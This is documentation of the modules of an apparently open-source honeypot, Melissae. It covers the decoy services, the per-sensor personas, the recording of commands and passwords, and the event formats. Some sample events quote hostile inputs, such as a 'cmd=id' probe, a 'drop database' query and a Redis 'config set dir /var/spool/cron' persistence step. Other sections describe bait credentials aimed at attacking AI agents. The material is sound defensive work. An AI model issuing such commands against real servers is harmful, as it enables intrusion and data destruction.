Modules
=======

Every honeypot is a container, so contributors can add new modules easily. v2.17 ships **9 native modules** and **3 CVE decoys**. None is enabled on a new sensor: you choose them with ``enable`` (see :ref:`configuring-modules`). The manager runs 3 system containers (plus Inspektor when enabled) and each sensor runs its daemon on the host. The detection rules that watch each module are listed in :ref:`rules-by-decoy`.

.. note::

   **Port conflict rule**: modules that bind the same host port cannot run together. ``telnet`` and ``cve-2026-24061`` both use port 23, ``http`` and ``cve-2025-55182`` both use port 80. ``enable`` warns about the conflict and ``start`` refuses to run until one of them is disabled.

Summary
-------

.. list-table::
   :header-rows: 1
   :widths: 16 28 12 14 30

   * - Module
     - Container(s)
     - Port
     - Network
     - Notes
   * - ``http``
     - melissae_proxy, melissae_web
     - 80
     - Default
     - Nginx site with a sign-in page or a leaked secrets file that holds the bait account
   * - ``ssh``
     - melissae_ssh
     - 22
     - Isolated
     - Weak credentials drawn per sensor, real shell
   * - ``ftp``
     - melissae_ftp
     - 21 + passive range
     - Default
     - Weak credentials drawn per sensor, passive ports drawn per sensor
   * - ``modbus``
     - melissae_modbus
     - 502
     - Default
     - PLC emulation
   * - ``mqtt``
     - melissae_mqtt
     - 1883
     - Default
     - Mosquitto broker
   * - ``telnet``
     - melissae_telnet
     - 23
     - Isolated
     - Weak credentials drawn per sensor, real shell
   * - ``mcp``
     - melissae_mcp
     - 8000
     - Isolated
     - Fake MCP server for AI agents: invented data and a bait account, nothing is executed
   * - ``mysql``
     - melissae_mysql, melissae_mysql_relay
     - 3306
     - Isolated
     - Real MySQL server, weak credentials and invented database drawn per sensor
   * - ``redis``
     - melissae_redis, melissae_redis_relay
     - 6379
     - Isolated
     - Real Redis server, open without a password
   * - ``cve-2026-24061``
     - melissae_cve_2026_24061
     - 23
     - Isolated
     - Telnet authentication bypass, root shell
   * - ``cve-2021-41773``
     - melissae_cve_2021_41773
     - 8080
     - Isolated
     - Apache 2.4.49 path traversal + CGI command execution
   * - ``cve-2025-55182``
     - melissae_cve_2025_55182
     - 80
     - Isolated
     - React2Shell on a Next.js decoy, command execution

System services:

.. list-table::
   :header-rows: 1
   :widths: 28 22 50

   * - Service
     - Port
     - Role
   * - melissae_mongo (manager)
     - 127.0.0.1:27017
     - Data store
   * - melissae_api (manager)
     - 127.0.0.1:5000
     - Flask API
   * - melissae_dashboard (manager)
     - 443, 8443
     - Dashboard (:443) + sensor enrollment and ingestion over mTLS (:8443)
   * - melissae_inspektor (manager, optional)
     - internal 8088
     - AI threat analyst
   * - Sensor daemon (host process)
     - 8444
     - Health and command endpoint, manager only

.. _sensor-persona:

Sensor Persona
--------------

Up to v2.9, every sensor shipped the same accounts, hostnames, web page and log paths, so a scanner could recognize a Melissae honeypot from a single connection. Since v2.10 each sensor draws its own **persona** the first time it runs ``install``, ``start`` or ``update``, and keeps it in ``sensor/.env`` (mode 600):

.. list-table::
   :header-rows: 1
   :widths: 30 70

   * - Key
     - Used for
   * - ``SHELL_HOSTNAME``
     - Hostname of the ``ssh``, ``telnet``, ``mcp``, ``mysql``, ``redis``, ``cve-2026-24061`` and ``cve-2025-55182`` containers, in the style of a cloud or VPS host (``ip-10-21-57-239``, ``srv-web-03``, ``atlas-07``, ``vmi4821937``…)
   * - ``SHELL_USER`` / ``SHELL_PASSWORD``
     - The weak account of ``ssh`` and ``telnet``, picked from about sixty common brute-force pairs (``admin:admin123``, ``pi:raspberry``, ``oracle:oracle``…)
   * - ``BAIT_USER`` / ``BAIT_PASSWORD``
     - The bait account that only the ``http`` and ``mcp`` decoys give away (``svc-deploy417``, ``ops_fra_204``… with a random password of 12 to 25 characters). ``ssh``, ``telnet``, ``mysql`` and ``redis`` accept it. See :ref:`bait-account`
   * - ``FTP_USER`` / ``FTP_PASSWORD``
     - The weak FTP account (``ftp:ftp123``, ``upload:upload``, ``backup:backup``…)
   * - ``FTP_PASV_MIN`` / ``FTP_PASV_MAX``
     - The FTP passive port range: 8 to 20 ports drawn between 30000 and 60000
   * - ``FTP_PASV_ADDRESS``
     - The address announced in passive replies. Filled with the sensor's public IPv4 when it has one, empty otherwise
   * - ``MYSQL_USER`` / ``MYSQL_PASSWORD``
     - The weak account of ``mysql``, picked from common brute-force pairs (``root:123456``, ``root:admin123``, ``dba:dba123``…). It has every right on the server
   * - ``REDIS_PASSWORD``
     - Empty, so that ``redis`` is open like the servers that get attacked. Set a value to ask for a password
   * - ``WEB_SITE`` / ``WEB_BRAND``
     - The page served by the web module (``nginx-welcome``, ``maintenance``, ``coming-soon``, ``portal``, ``company``, ``status``, ``webmail`` or ``client-area``) and the company name it shows. ``mcp``, ``mysql``, ``redis`` and ``cve-2025-55182`` use the same name
   * - ``WEB_LURE``
     - The secrets file that the web module leaves within reach: ``env``, ``git``, ``mcp``, ``sftp``, ``compose`` or ``script``, drawn among those that suit the page. Set it to ``none`` to leave no file. See :ref:`web-lure`
   * - ``APP_STACK``, ``APP_DATABASE``, ``APP_USER``, ``APP_PASSWORD``
     - The application behind the site (``laravel``, ``django``, ``node``, ``symfony``, ``rails`` or ``spring``) and its database account. The ``env``, ``mcp`` and ``compose`` secrets files name it, ``mysql`` holds its tables and accepts the account, and ``redis`` holds its cache
   * - ``PERSONA_SEED``
     - A secret from which each decoy derives the details it invents (application name, order of the settings, wording, session cookie), so that nobody can compute them from the public source code
   * - ``LOGS_ROOT``
     - Where the raw honeypot logs live on the host (``/srv/docker/log``, ``/opt/stack/log``…). ``sensor/logs`` becomes a link to it, so the logs path seen from inside a container no longer names Melissae
   * - ``SHELL_SUBNET``
     - The addresses of the network of the shell honeypots, among those that Docker hands out by itself (``172.24.0.0/16``, ``192.168.96.0/20``…) and that the machine does not use. When another network needs them, new ones are drawn at the next start
   * - ``SHELL_SPOOL``
     - The name of the folder that receives the records inside the shell honeypots and the databases. A visitor can see it in the list of the mounts

Show and change it from the sensor CLI:

.. code-block:: text

   sensor:my-sensor [6 active] > persona
   SHELL_HOSTNAME    ip-10-21-57-239
   SHELL_USER        guest
   SHELL_PASSWORD    guest
   BAIT_USER         svc-deploy417
   BAIT_PASSWORD     hT7mRk2vXq9sWb4N
   FTP_USER          ftpuser
   FTP_PASSWORD      123456
   FTP_PASV_MIN      56650
   FTP_PASV_MAX      56659
   FTP_PASV_ADDRESS  (unset)
   MYSQL_USER        root
   MYSQL_PASSWORD    admin123
   REDIS_PASSWORD    (unset)
   WEB_SITE          maintenance
   WEB_BRAND         Oakport Networks
   WEB_LURE          env
   APP_STACK         laravel
   APP_DATABASE      oakport_prod
   APP_USER          oakport
   APP_PASSWORD      Yp4Tn8wRc2LqZ7vK
   PERSONA_SEED      0f6b1c7d92e84a35b1d07c5e6fa92384
   LOGS_ROOT         /opt/stack/log
   SHELL_SUBNET      172.24.0.0/16
   SHELL_SPOOL       relay01

   sensor:my-sensor [6 active] > persona rotate    # draw new values, then run restart

- **Edit by hand**: change a value in ``sensor/.env``, then ``restart``. The CLI checks every value before it starts the modules and refuses an invalid one (reserved user names such as ``root``, an out-of-range port, an unknown site, a ``BAIT_USER`` equal to the user of another decoy). Write a password that contains ``$``, ``#`` or ``\`` between single quotes (``SHELL_PASSWORD='P@ss$word'``): Docker Compose can change it otherwise, and the decoy would expect another password. The CLI refuses a value that would be changed.
- ``persona rotate`` draws everything again except ``LOGS_ROOT`` and the bait account, and rewrites the web page and its secrets file. The bait account is kept because an attacker may use it long after reading it.
- The credentials of v2.9 and older (``user:admin``, ``admin:telnet``, ``ftpuser:ftppass``) are never drawn: they are part of the public fingerprint.
- The modules refuse to start without a persona: run them with ``melissae-sensor.sh``, not with ``docker compose`` directly.

.. important::

   Open the FTP passive range shown by ``persona`` in the sensor's firewall, next to port 21. When the sensor sits behind NAT, or has no public address of its own (cloud instance with an elastic IP), set ``FTP_PASV_ADDRESS`` to its public IPv4, otherwise clients connect to the private address and transfers fail.

Each sensor also draws values that are not in ``sensor/.env``: the layout and the wording of the pages, the tables and the customers of the invented company, the names of the MCP tools, the model of the Modbus controller. They come from ``PERSONA_SEED``, so they do not change when a decoy restarts.

The decoys also behave like the stock software they imitate: the web site is served by nginx itself, with its own error pages and status codes, the FTP server with vsftpd's stock banner and replies, and the shells log through the system's own syslog. Nothing in the files an attacker can read inside a container names Melissae.

The source code of Melissae is public, so a file that would be the same on every sensor could be recognized by its hash. The programs that record the logins and the commands are therefore compiled **on each sensor**, with names, texts and settings drawn during the build: two sensors do not have the same ``sshd``, ``bash`` or ``vsftpd``.

.. note::

   No honeypot is undetectable. Someone who already has a shell and compares ``bash`` or ``sshd`` with the official package of the distribution sees that the file was modified, although nothing in it says by whom.

Shell Isolation & Log Integrity
-------------------------------

The modules that hand out a shell (``ssh``, ``telnet`` and the CVE decoys) and the ``mcp``, ``mysql`` and ``redis`` decoys run on the ``melissae_shells`` Docker network (bridge ``melissae-sh0``, addresses drawn for each sensor: ``SHELL_SUBNET``):

- **No outbound access**: the egress firewall (``melissae-firewall.sh``) drops every connection opened from this network, so a compromised honeypot cannot be used to attack other hosts or download payloads. The ``Sensors`` page shows its state for each sensor, and ``firewall status`` shows it on the sensor.
- **No container-to-container traffic** on the network.
- **Logs out of the attacker's reach**: the authentication log and ``/dev/log`` cannot be written by the session user, and the client IP comes from the connection itself, never from reverse DNS (an attacker controls their own PTR record).
- **Commands attributed to real logins**: ``bash`` itself sends each command through syslog to ``commands.log``, and the sensor accepts a command only from an IP that logged in to the same module within the last 24 hours, so forged lines cannot blame an arbitrary address. Authentication lines are only accepted from root-owned processes, so the session user cannot forge a login.

.. warning::

   ``cve-2026-24061`` hands out a real root shell inside its container, so nothing inside that container is safe from the attacker. Its events show what the attacker did, but they are not tamper-proof: an attacker can still replay commands under an IP that has logged in.

.. _command-recording:

Command Recording
-----------------

The ``ssh``, ``telnet`` and ``cve-2026-24061`` decoys record what the attacker sends to the shell, each command as one ``kind: command`` event. The recording is compiled inside ``bash``: there is no setting to read or to remove, and ``/etc/profile``, ``/etc/bash.bashrc`` and the environment are those of Ubuntu.

What is recorded:

- the commands typed at the prompt, including after ``sh``, which is bash in these decoys. A command sent several times in a row gives one event each time, and a loop is recorded once, as it was typed;
- over SSH, the commands sent without a terminal (``ssh host 'uname -a; id'``) and the scripts sent to the shell on its standard input, line by line, up to 200 lines per shell;
- a command that is still running when the session ends;
- the commands typed after the attacker turned the shell history off (``HISTSIZE=0``, ``set +o history``), or in a shell started without its settings (``bash --norc``, ``env -i bash``).

Two things are only seen from the outside:

- **File transfers**: ``sftp`` and recent versions of ``scp`` appear as ``/usr/lib/openssh/sftp-server``, without the names of the files. The older ``scp`` protocol shows the destination (``scp -t /tmp/bot.sh``).
- **Other programs**: a script file, a downloaded binary or another interpreter appears as the command that started it, not what it does next.

.. _decoy-limits:

Resource Limits
---------------

Every decoy container runs with ``no-new-privileges``, so a process cannot gain rights through a setuid binary, and with a cap on its memory and its number of processes. A fork bomb or a memory leak started by an attacker stays inside its container:

.. list-table::
   :header-rows: 1
   :widths: 50 25 25

   * - Container
     - Memory
     - Processes
   * - melissae_ftp, melissae_telnet
     - 256 MB
     - 512
   * - melissae_ssh, melissae_modbus
     - 256 MB
     - 256
   * - melissae_proxy, melissae_mqtt
     - 256 MB
     - 64
   * - melissae_mcp
     - 256 MB
     - 192
   * - melissae_mysql
     - 512 MB
     - 256
   * - melissae_redis
     - 256 MB
     - 256
   * - melissae_mysql_relay, melissae_redis_relay
     - 256 MB
     - 32
   * - melissae_cve_2025_55182
     - 256 MB
     - 256
   * - melissae_guard
     - 160 MB
     - 16
   * - melissae_web
     - 128 MB
     - 32
   * - melissae_cve_2021_41773
     - 128 MB
     - 96
   * - melissae_cve_2026_24061
     - 128 MB
     - 64

The Docker logs of each container are capped at three files of 10 MB, so an attacker cannot fill the disk through them. The raw honeypot logs that the sensor parses are separate files, under the persona's ``LOGS_ROOT``.

Event Format
------------

Every module produces events with the same core fields:

.. code-block:: json

   {
     "protocol": "ssh",
     "date": "2026-12-18",
     "hour": "10:00:00",
     "timestamp": "2026-12-18T10:00:00.123456Z",
     "ip": "203.0.113.7",
     "action": "Login failed",
     "user": "root",
     "password": "toor",
     "port": 51022,
     "sensor_id": "dmz-paris-01"
   }

Optional fields: ``user``, ``password`` (login attempts over SSH, Telnet, FTP, MySQL, Redis and the web sign-in page), ``path``, ``user-agent``, ``port``, ``status`` (HTTP status code), ``cve`` (CVE decoys), ``client`` (name and version declared by an MCP client), ``body`` (body of a web request), ``sha256``, ``size`` and ``file_type`` (:ref:`dropped files <file-capture>`), ``bait`` (name of the bait account, when the event gave it away or used it) and ``kind``: ``command`` for a command sent to a shell, run through a CVE, for a database query or for an MCP tool call, ``bait`` for a login attempt with the bait account, ``lure`` for a request that got the secrets file of the web decoy, ``file`` for a dropped file. ``sensor_id`` is added by the manager from the sensor's certificate. All of these fields can be searched in :ref:`MQL <mql>`.

Bytes that cannot be displayed are written as ``\x16``. A port scanner such as Nmap sends probes for many protocols to every port, so a web decoy records lines like ``\x16\x03\x01…`` with the action ``INVALID``: this is normal. ``http``, ``cve-2021-41773`` and ``cve-2025-55182`` all give events with the protocol ``http``, as does ``mcp`` for the requests that are not MCP. An event does not say which of them received the request.

.. _password-capture:

Password Capture
----------------

The ``ssh``, ``telnet``, ``ftp``, ``mysql`` and ``redis`` modules, and the sign-in page of the ``http`` module, record the **username and password of every login attempt**, accepted or not. ``cve-2026-24061`` only records the usernames of its failed logins. To do so, the images of ``ssh``, ``telnet`` and ``ftp`` build OpenSSH, vsftpd and the Telnet server from the sources of the distribution with a small patch, kept in ``modules/logins/``. The behaviour seen by the attacker does not change.

- **Exact values**: what the attacker typed is kept as is, up to 128 bytes over SSH, Telnet and FTP. Unprintable characters are shown escaped (``\x1b``), and an empty password is recorded as empty.
- **MySQL**: the relay reads the password that the client sends. A few old clients only send a fingerprint of it: the password is then recorded when it is a common one, otherwise the event holds the username alone.
- **No forged entries**: the values are encoded in the raw logs, so a username or password that imitates a log line cannot create a false event.
- **Where they appear**: in the insights, the attacker's profile, the search and its JSON export, and the evidence of the campaigns.
- **Where they never appear**: in the :doc:`integration API <api>`, the STIX exports, the :doc:`notifications` and :doc:`Inspektor <inspektor>`.
- **Retention**: they are part of the events and are deleted with them, after 30 days by default (see :ref:`scheduled-jobs`).

To keep the usernames without the passwords, add this line to ``sensor/.env`` and run ``start``:

.. code-block:: text

   RECORD_PASSWORDS=no

The bodies of the web requests are then left out too, because they can hold a password.

The setting is specific to each sensor. Passwords already recorded stay until they expire.

.. note::

   Attackers sometimes try passwords stolen from real people. Depending on your country and organization, recording them may require a legal basis: check before you deploy, or turn the recording off.

.. _file-capture:

Dropped Files
-------------

Each file that an attacker leaves on the ``ssh``, ``telnet``, ``ftp`` or ``mysql`` decoy gives an event, whether it was uploaded, copied with ``scp`` or ``sftp``, written from the shell or by a query (``INTO DUMPFILE``):

.. code-block:: json

   {
     "protocol": "ssh",
     "ip": "203.0.113.7",
     "action": "File dropped",
     "kind": "file",
     "path": "/tmp/kworkerd",
     "user": "guest",
     "sha256": "5f9162ab3ab2c8c338e1ed653aedc3044f597a071e6550683db1f398db82840d",
     "size": 461192,
     "file_type": "elf-aarch64"
   }

- **Only the description leaves the sensor**: name, size, type and SHA-256. The files themselves are never sent to the manager. Files dropped over SSH, Telnet and MySQL disappear when their container restarts. Those uploaded over FTP stay in ``modules/ftp/server/``: treat them as malware.
- **File type**: read from the content, not from the name: ``elf-x86_64``, ``elf-arm``, ``elf-mips``…, ``script``, ``pe``, ``php``, archives, ``text``…
- **Detection**: a program or a script raises MLS030 (critical). Its name or its folder can raise others: offensive tooling (MLS021), cryptominer (MLS038), persistence (MLS040), IoT botnet (MLS043). The attackers that drop the same file, whatever its name, are linked in a :ref:`campaign <campaigns>`. Search for one with ``sha256:<hash>``.
- **Nothing shows inside the decoy**: the files are read from another container, without changing their access time.
- **What is left out**: empty files, the shell history, and copies of the programs that the decoy ships (``cp /bin/sh /tmp/x``).

**Who dropped it.** All the visitors of a decoy share the same account, so the sensor looks for proof, in this order: the log of the FTP or SFTP transfer, a command that names the file, then the only address connected at that time. For MySQL, only a query that names the file counts. Without any proof, **no event is sent**: the file stays in ``files/files.log`` on the sensor, and the daemon log says how many files had no certain author.

**Limits.** A sensor identifies up to 240 files per minute for each decoy. During a flood, the files above that number are not recorded and the log of ``melissae_guard`` says so. The CVE and Redis decoys are not covered: what an attacker writes through Redis is in the recorded commands.

Web
---

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - Web server
     - nginx:1
     - melissae_proxy
   * - Sign-in service
     - python:3.13-slim (built locally)
     - melissae_web

.. code-block:: json

   [
     {"protocol": "http", "ip": "203.0.113.7", "action": "GET", "path": "/wp-login.php", "status": 404, "user-agent": "Mozilla/5.0"},
     {"protocol": "http", "ip": "203.0.113.7", "action": "POST", "path": "/cgi-bin/luci", "status": 404, "body": "cmd=id"},
     {"protocol": "http", "ip": "203.0.113.7", "action": "Login failed", "path": "/login", "status": 200, "user": "admin", "password": "admin123"},
     {"protocol": "http", "ip": "203.0.113.7", "action": "GET", "path": "/.env", "status": 200, "kind": "lure", "bait": "svc-deploy417"}
   ]

- nginx serves the site by itself, with its stock behaviour: its own error pages and ``405`` for unsupported methods. Its configuration lives in ``modules/web/conf``.
- **Request bodies** are recorded in ``body``, whatever the path. They are shown in the search and its JSON export, never in the integration API, the STIX exports, the alerts or Inspektor.
- **Sign-in page**: a sensor whose ``WEB_SITE`` is ``portal``, ``webmail`` or ``client-area`` shows a sign-in form that works. Its address and the names of its fields are drawn. It refuses every account, bait account included, with the same answer and the same delay. Each attempt is recorded as a login (see :ref:`password-capture`), and five within five minutes raise MLS031. The container behind it has no outbound access.
- Every request is recorded, whatever its method. A line that is not valid HTTP (a TLS handshake or a binary probe sent to port 80, for example) is recorded with the action ``INVALID`` and its raw content in ``path``.
- The site is the content of ``sensor/persona/web/``, written from the persona (``WEB_SITE``, ``WEB_BRAND``, ``WEB_LURE``). To expose your own website, replace the files in that folder: they are kept until the next ``persona rotate``. Set ``WEB_LURE=none`` if the secrets file does not suit your site.

.. _web-lure:

Leaked Secrets File
^^^^^^^^^^^^^^^^^^^

Scanners look for configuration files left on web servers. The web decoy leaves **one** within their reach, and the :ref:`bait account <bait-account>` is inside:

.. list-table::
   :header-rows: 1
   :widths: 15 45 40

   * - ``WEB_LURE``
     - What is exposed
     - Drawn for the sites
   * - ``env``
     - The ``/.env`` file of an application
     - ``maintenance``, ``coming-soon``, ``portal``, ``status``, ``webmail``, ``client-area``
   * - ``git``
     - The ``/.git/`` folder of the site: a complete repository that tools such as git-dumper rebuild. The account is in the address of the remote (``/.git/config``)
     - ``nginx-welcome``, ``maintenance``, ``coming-soon``, ``company``, ``status``
   * - ``mcp``
     - The configuration of an AI coding tool (``mcp.json``), which gives access to the server
     - ``coming-soon``, ``company``, ``status``
   * - ``sftp``
     - The settings of a code editor that publishes the site (``.vscode/sftp.json``, ``sftp-config.json`` or ``.ftpconfig``)
     - ``coming-soon``, ``company``, ``webmail``, ``client-area``
   * - ``compose``
     - The Docker Compose file of the application
     - ``maintenance``, ``portal``, ``status``, ``client-area``
   * - ``script``
     - A script that copies or publishes the site
     - ``nginx-welcome``, ``maintenance``, ``company``
   * - ``none``
     - Nothing
     - Never drawn: set it by hand

A sensor that exposed everything at once would look like a trap, so the other files answer ``404``. For the same reason:

- the content is drawn for each sensor, and dated like an old site;
- every visitor gets the same content, so comparing two connections shows nothing;
- it holds no cloud or payment key: anyone can test such a key with its provider and see that it is false. The only secrets that work are the bait account and, in ``env``, ``mcp`` and ``compose``, the database account of the application, which the ``mysql`` decoy accepts.

A request that gets the file has ``kind: lure`` and raises MLS032. Automated scanners do this all day long, so the score is moderate: what matters is the login that may follow, which raises MLS028.

To change it, edit ``WEB_LURE`` in ``sensor/.env``, then run ``start``.

SSH
---

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - SSH server
     - ubuntu:24.04 + OpenSSH (built locally)
     - melissae_ssh

.. code-block:: json

   [
     {"protocol": "ssh", "ip": "203.0.113.7", "action": "Login failed", "user": "root", "password": "toor", "port": 51022},
     {"protocol": "ssh", "ip": "203.0.113.7", "action": "Login successful", "user": "guest", "password": "guest", "port": 51040},
     {"protocol": "ssh", "ip": "203.0.113.7", "action": "uname -a", "kind": "command"}
   ]

- The account comes from the persona (``SHELL_USER`` / ``SHELL_PASSWORD``), the hostname from ``SHELL_HOSTNAME``. No account is built into the image.
- Each login attempt produces **one event** with its username and password, even when the same pair is tried several times in a row.
- Every command sent to the shell, with or without a terminal, is logged as a ``kind: command`` event and shows up in the attacker's shell session replay. See :ref:`command-recording`.
- **One client cannot keep the others out**: an address can hold 40 connections that have not logged in yet, out of 100 for the whole decoy.

FTP
---

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - FTP server
     - debian:bookworm-slim + vsftpd (built locally)
     - melissae_ftp

.. code-block:: json

   [
     {"protocol": "ftp", "ip": "203.0.113.7", "action": "Connection established"},
     {"protocol": "ftp", "ip": "203.0.113.7", "action": "Login failed", "user": "anonymous", "password": "guest@example.com"},
     {"protocol": "ftp", "ip": "203.0.113.7", "action": "Login successful", "user": "backup", "password": "backup"},
     {"protocol": "ftp", "ip": "203.0.113.7", "action": "PUT /bot.sh (2048 bytes)", "user": "backup"},
     {"protocol": "ftp", "ip": "203.0.113.7", "action": "DELETE /bot.sh", "user": "backup"}
   ]

- Each transfer produces **one event** with its outcome: ``PUT /file (N bytes)`` or ``GET /file (N bytes)`` when it succeeds, ``(failed)`` when the server refuses it, and ``(refused)`` when the client never opened the data connection. Other commands are logged as ``LIST``, ``CD``, ``MKDIR``, ``RMDIR``, ``DELETE``, ``RENAME FROM`` / ``RENAME TO``, ``SITE``…
- Commands typed after a login are not counted as credential attempts.
- The folder shared with the container is ``modules/ftp/server``: uploaded files land in ``modules/ftp/server/<FTP_USER>/``, which git ignores. Each one is identified: see :ref:`file-capture`. The base configuration is ``modules/ftp/conf/vsftpd.conf``.
- The account comes from the persona (``FTP_USER`` / ``FTP_PASSWORD``) and is created when the container starts. No account is built into the image.
- Both **active** (``PORT``) and **passive** (``PASV``) modes work. Passive mode uses the persona's port range (``FTP_PASV_MIN``–``FTP_PASV_MAX``), published by the container: open it in the sensor's firewall, and set ``FTP_PASV_ADDRESS`` behind NAT (see :ref:`sensor-persona`).

Modbus
------

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - Modbus TCP server
     - python:3.11-slim
     - melissae_modbus

.. code-block:: json

   [
     {"protocol": "modbus", "ip": "203.0.113.7", "action": "Read request - Read Holding Registers"},
     {"protocol": "modbus", "ip": "203.0.113.7", "action": "Write request - Write Multiple Registers"}
   ]

- **One device per sensor**: a Schneider Electric controller (M340, M580, M221, M241, Premium, Quantum), a Schneider power meter, or a Siemens controller, drawn from ``PERSONA_SEED``. Its model and firmware version stay the same after a restart, as on real hardware.
- **Identification**: the device answers the standard identification request (function 43) with its vendor, model and version. The Siemens one answers that it does not know this function, as the Modbus server of these controllers does.
- **Values that live**: many registers are empty, some are fixed settings, and the measures move slowly. A value written by an attacker stays until the restart.
- The decoy serves up to 32 connections per address and 512 in total. The next ones are closed and recorded as ``Connection refused - Too many connections``.

Detection: MLS007 (write request, high) and MLS049 (read or identification, low).

MQTT
----

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - Mosquitto broker
     - eclipse-mosquitto:2
     - melissae_mqtt

.. code-block:: json

   [
     {"protocol": "mqtt", "ip": "203.0.113.7", "action": "Client connected"},
     {"protocol": "mqtt", "ip": "203.0.113.7", "action": "Subscribe to \"#\"", "user": "auto-1F2A"}
   ]

- A subscription to several topics produces one event per topic. ``user`` is the MQTT client id.

Telnet
------

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - Telnet server
     - ubuntu:24.04 + inetutils-telnetd (built locally)
     - melissae_telnet

.. code-block:: json

   [
     {"protocol": "telnet", "ip": "203.0.113.7", "action": "Login failed", "user": "admin", "password": "7ujMko0admin"},
     {"protocol": "telnet", "ip": "203.0.113.7", "action": "Login successful", "user": "guest", "password": "guest"},
     {"protocol": "telnet", "ip": "203.0.113.7", "action": "cat /proc/cpuinfo", "user": "guest", "kind": "command"}
   ]

- The account and hostname come from the persona (``SHELL_USER`` / ``SHELL_PASSWORD``, ``SHELL_HOSTNAME``), as for SSH.
- **One login attempt per connection**: the server closes the connection after a failed login. Brute-force tools then open a new one for each password, so every password of their list is recorded. ``cve-2026-24061`` does the same.
- A client that does not answer the Telnet negotiation gets the login prompt after 5 seconds.
- Commands are recorded as for SSH (see :ref:`command-recording`).
- Raw logs are written to ``sensor/logs/telnet/`` (``auth.log`` and ``commands.log``), where ``sensor/logs`` links to the persona's ``LOGS_ROOT``.

.. _mcp-decoy:

MCP
---

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - MCP server
     - python:3.13-slim with a small Python server (built locally)
     - melissae_mcp

The Model Context Protocol (MCP) is how AI agents reach external tools: databases, files, internal services. A server left open on the Internet gives these tools to anyone. This decoy imitates one, to record who looks for them and what they do with them.

It listens on port 8000 and answers like a server built with the official Python SDK, on ``/mcp`` (current transport) and ``/sse`` (older one). It offers five to seven tools. Their names, descriptions and arguments are drawn, so ``run_query`` is ``execute_sql`` or ``db_query`` on another sensor:

.. list-table::
   :header-rows: 1
   :widths: 30 70

   * - Tool
     - What it answers
   * - ``list_tables``, ``run_query``
     - A read-only database with customers, invoices, jobs and staff. The highest number of rows is drawn, between 20 and 500
   * - ``list_files``, ``read_file``
     - A few operations files, with an inventory of the servers among them
   * - ``list_servers``
     - The servers of the company, with the user name used to reach them
   * - ``describe_table``, ``search_files``
     - The columns of a table, and a search in the files. Only on some sensors

**The data is invented, the database is real**: the queries run on a small SQLite database kept in memory, filled with the company of the persona. Joins, functions and errors are therefore those of SQLite. Nothing can be changed: writing, attaching a file or loading an extension is refused, and a query is stopped after 1.5 seconds. The files and the servers exist only as text: no tool runs a command.

.. code-block:: json

   [
     {"protocol": "mcp", "ip": "203.0.113.95", "action": "initialize", "path": "/mcp", "user-agent": "python-httpx/0.28.1", "status": 200, "client": "claude-code 2.1.0"},
     {"protocol": "mcp", "ip": "203.0.113.95", "action": "read_file {\"path\": \"inventory.ini\"}", "path": "/mcp", "user-agent": "python-httpx/0.28.1", "kind": "command", "status": 200, "client": "claude-code 2.1.0", "bait": "svc-deploy417"}
   ]

- Each tool call is recorded as a ``kind: command`` event: the name of the tool, then its arguments. The calls appear in the attacker's session replay.
- ``client`` is the name that the client gives in its handshake. **Anyone can declare any name**: it is a clue, not an identity.
- The other requests (``/``, ``/.env``, a scanner's probe…) are recorded as ordinary ``http`` events.
- An address can hold 32 connections, out of 128 for the whole decoy. The container has a read-only root filesystem, a reduced set of capabilities and no outbound access.

Detection: MLS026 (discovery of the server, low), MLS027 (tool called, high), MLS050 (tool used against its server, critical) and MLS028 (bait account used, critical).

To check the decoy after enabling it:

.. code-block:: bash

   curl -s http://<sensor-ip>:8000/mcp \
     -H 'Content-Type: application/json' \
     -H 'Accept: application/json, text/event-stream' \
     -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}'

The answer gives the names of the tools and of their arguments on this sensor. Send the request again with ``tools/call`` and one of them, for example ``"method":"tools/call","params":{"name":"list_tables","arguments":{}}``. Then look for ``protocol:mcp`` in the search, and for MLS027 in the alerts.

.. _mysql-decoy:

MySQL
-----

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - MySQL server
     - ubuntu:24.04 + mysql-server 8.0 (built locally)
     - melissae_mysql
   * - Relay
     - ubuntu:24.04 with a small Python relay (built locally)
     - melissae_mysql_relay

A **real MySQL server**, as Ubuntu ships it: versions, errors and system tables are the usual ones. The attacker reaches it through a relay, which records the logins and the queries and passes everything on. The relay shares the network of the server and nothing else: an attacker who takes the server sees neither the relay nor the logs.

Three accounts open it: the weak one (``MYSQL_USER``), the :ref:`bait account <bait-account>`, and the one of the application (``APP_USER``), which only sees its own database. This database holds the customers, invoices, jobs and staff of the company invented for the sensor, in the tables of a Laravel, Django, Node, Symfony, Rails or Spring application. The ``mcp`` decoy shows the same company.

.. code-block:: json

   [
     {"protocol": "mysql", "ip": "203.0.113.21", "action": "Login successful", "user": "root", "password": "admin123", "port": 46382},
     {"protocol": "mysql", "ip": "203.0.113.21", "action": "show databases", "user": "root", "kind": "command", "port": 46382},
     {"protocol": "mysql", "ip": "203.0.113.21", "action": "drop database oakport_prod", "user": "root", "kind": "command", "port": 46382}
   ]

- Writing files (``INTO OUTFILE``, ``INTO DUMPFILE``) and loading functions from a library work, as on a badly configured server: attackers look for that. The files are identified (see :ref:`file-capture`).
- A login with the right password for a database that no longer exists counts as successful, although the server then refuses the connection.
- See `What Both Databases Share`_ for the limits and the renewal of the data.

Detection: MLS033 (brute force), MLS034 (login), MLS051 (accounts or server files read), MLS036 (takeover) and MLS037 (destruction or ransom).

.. _redis-decoy:

Redis
-----

.. list-table::
   :header-rows: 1
   :widths: 20 30 30

   * - Type
     - Image
     - Container
   * - Redis server
     - ubuntu:24.04 + redis-server 7.0 (built locally)
     - melissae_redis
   * - Relay
     - python:3.13-slim with a small Python relay (built locally)
     - melissae_redis_relay

A **real Redis server**, open without a password and filled with the cache of the same application. It works like the MySQL decoy: a relay records everything and passes it on.

.. code-block:: json

   [
     {"protocol": "redis", "ip": "203.0.113.28", "action": "config set dir /var/spool/cron", "kind": "command", "port": 40112},
